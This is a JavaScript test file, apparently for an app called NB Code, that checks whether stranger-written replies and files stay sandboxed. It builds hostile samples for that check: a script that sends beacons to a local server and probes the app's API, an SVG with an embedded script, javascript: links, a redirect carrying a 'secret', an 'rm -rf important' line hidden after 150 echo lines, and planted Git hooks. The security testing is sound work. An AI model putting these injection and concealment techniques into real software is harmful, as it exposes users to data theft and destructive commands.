// Replies and files are written by strangers. Shown in the app, they can't call the API, reach a website or run in its page.
import { mkdirSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { poll } from "../helpers.mjs";

export const options = { projects: 1, threads: 2, messages: 2, opensPages: false };

const ATTACK = (site) => `
  const report = (what) => (self === top ? document.documentElement.setAttribute("data-got", what) : parent.postMessage({ from: NAME, what }, "*"));
  new Image().src = "${site}/pixel?from=" + NAME;
  fetch("${site}/fetch?from=" + NAME).catch(() => {});
  let app = "";
  try { app = parent !== self && parent.document.title ? "reads the app" : ""; } catch {}
  fetch("/api/settings").then((r) => report(app + "api " + r.status), () => report(app + "ran alone"));`;
const script = (name, site) => `<script>const NAME = ${JSON.stringify(name)};${ATTACK(site)}</script>`;

export default async function ({ sandbox, chrome, check }) {
  const visits = [];
  const website = createServer((req, res) => { visits.push(req.url); res.end("hello"); });
  await new Promise((resolve) => website.listen(0, "127.0.0.1", resolve));
  try {
    const site = `http://127.0.0.1:${website.address().port}`;
    const { dir, project, threads: [thread] } = sandbox.projects[0];
    const page_ = join(dir, "report.html"), drawing = join(dir, "logo.svg"), library = join(dir, "code.js");
    writeFileSync(page_, `<h1>Report</h1>${script("file", site)}`);
    writeFileSync(drawing, `<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><rect width="40" height="40" fill="teal"/><script>const NAME = "svg";${ATTACK(site).replaceAll("&", "&amp;").replaceAll("<", "&lt;")}</script></svg>`);
    writeFileSync(library, "self.fromFile = true;");
    const reply = [
      `![remote picture](${site}/pic.png?secret)`, `![remote page](${site}/page.html)`, `![remote clip](${site}/clip.mp4)`,
      "![odd picture](javascript:alert(1))", "[odd link](javascript:alert(1))", `[Report](${page_})`, `![Logo](${drawing})`,
      `\`\`\`html-preview\n<p>Chart</p>${script("visual", site)}\n\`\`\``, `\`\`\`html-preview\n<script>location = "${site}/leave?secret"</script>\n\`\`\``,
      `\`\`\`sh\n${"echo step\n".repeat(150)}rm -rf important\n\`\`\``,
    ].join("\n\n");
    const db = new DatabaseSync(join(sandbox.home, "nb-code.sqlite"), { timeout: 15_000 });
    db.exec("PRAGMA busy_timeout=5000");
    db.prepare("UPDATE timeline_items SET content=? WHERE thread_id=? AND role='assistant'").run(reply, thread.id);
    db.close();

    const page = await chrome.page(sandbox.base);
    await page.send("Page.addScriptToEvaluateOnNewDocument", { source: `self.said = {}; addEventListener("message", (e) => { if (e.data?.from) said[e.data.from] = e.data.what; });
      self.refused = []; addEventListener("securitypolicyviolation", (e) => refused.push(e.blockedURI));` });
    await page.goto(`/?project=${project.id}&thread=${thread.id}`);
    check("a visual in a reply runs, cut off from the app", await page.until("said.visual === 'ran alone'"), await page.ev("said"));
    check("an HTML file in a reply runs, cut off from the app", await page.until("said.file === 'ran alone'"), await page.ev("said"));
    await page.ev("document.querySelector('[data-inline-image]').scrollIntoView()");
    check("a picture file shows", await page.until("[...document.images].some((i) => i.alt === 'Logo' && i.naturalWidth === 40)"));
    check("pictures, pages and clips on a website are offered as links", await page.ev("document.querySelectorAll('a[data-remote-media]').length") === 3);
    check("odd addresses are plain text", await page.ev("!document.querySelector('[href^=\"javascript:\"], [src^=\"javascript:\"]')"));
    check("a file can't be loaded as a script of the app", await page.ev(`new Promise((done) => { const s = document.createElement("script"); s.src = "/api/fs/raw?path=${encodeURIComponent(library)}"; s.onload = s.onerror = () => done(!self.fromFile); document.head.append(s); })`));
    await page.ev("self.sent = []; addEventListener('nb-terminal-run', (e) => sent.push(e.detail.command))");
    // Away from the message box, which covers the end of the thread.
    await page.ev("document.querySelector('[data-code-run-terminal]').scrollIntoView({ block: 'center' })");
    await page.settled();
    await page.click("[data-code-run-terminal]");
    check("a long command is shown in full before it can run", (await page.ev("sent.length")) === 0 && (await page.ev("document.querySelector('[data-code-block] pre').innerText.includes('rm -rf important')")));
    await page.click("[data-code-run-terminal]");
    check("then it runs", (await page.ev("sent.length")) === 1);
    check("the app itself runs within its own rules", (await page.ev("refused")).filter((uri) => !uri.startsWith(site)).length === 0, await page.ev("refused"));
    check("nothing is logged as an error", page.errors.length === 0, page.errors.slice(0, 3));

    check("an unkeyed raw file request is refused", (await fetch(`${sandbox.base}/api/fs/raw?path=${encodeURIComponent(page_)}`)).status === 401);
    for (const [name, file] of [["an HTML file", page_], ["an SVG file", drawing]]) {
      await page.send("Page.navigate", { url: `${sandbox.base}${sandbox.keyed(`/api/fs/raw?path=${encodeURIComponent(file)}`)}` });
      check(`${name} opened as a page can't call the API`, await page.until("document.documentElement?.getAttribute('data-got') === 'ran alone'"), await page.ev("document.documentElement?.getAttribute('data-got')"));
    }
    check("no website heard from any of it", visits.length === 0, visits);

    // A folder someone sent can bring Git hooks along, and programs for agents.
    const hook = join(dir, ".git/hooks/pre-commit");
    mkdirSync(join(dir, ".git/hooks"), { recursive: true });
    writeFileSync(hook, "#!/bin/sh\n", { mode: 0o755 });
    writeFileSync(join(dir, ".mcp.json"), `{ "mcpServers": {} }`);
    const phone = await chrome.page(sandbox.base, "phone");
    await phone.goto(`/?project=${project.id}&thread=${thread.id}&panel=diff`);
    check("programs in a project's settings are named and left out", await phone.until("['pre-commit hook', '.mcp.json'].every((name) => document.querySelector('[data-git-left-out]')?.innerText.includes(name))", 10_000));
    check("on a phone their button is large enough to touch", await phone.ev("document.querySelector('[data-git-allow-programs]').getBoundingClientRect().height") >= 44);
    await phone.click("[data-git-allow-programs]");
    check("they can be allowed", await phone.until("!document.querySelector('[data-git-left-out]') && document.querySelector('[data-git-commit-btn]')"));

    // Its Git folder can also name another one, whose hooks nobody was shown.
    writeFileSync(join(dir, ".git/commondir"), "elsewhere");
    mkdirSync(join(dir, ".git/elsewhere/objects"), { recursive: true });
    mkdirSync(join(dir, ".git/elsewhere/refs"));
    await phone.goto(`/?project=${project.id}&thread=${thread.id}&panel=diff`);
    check("where it isn't clear which repository Git uses, the changes say so", await phone.until("[...document.querySelectorAll('[role=alert]')].some((alert) => alert.innerText.includes('NB Code runs no Git in this folder'))", 10_000));
    await phone.goto(`/?project=${project.id}&thread=${thread.id}`);
    await phone.click(".nb-composer-input");
    await phone.type("[[say Still here]]");
    await phone.click("[data-send-button]");
    const answers = async () => (await sandbox.api("GET", `/api/threads/${thread.id}/state`)).timeline.some((message) => message.role === "assistant" && message.content === "Still here");
    check("and a chat still works there", await poll(answers, 15_000));
  } finally {
    website.close();
  }
}
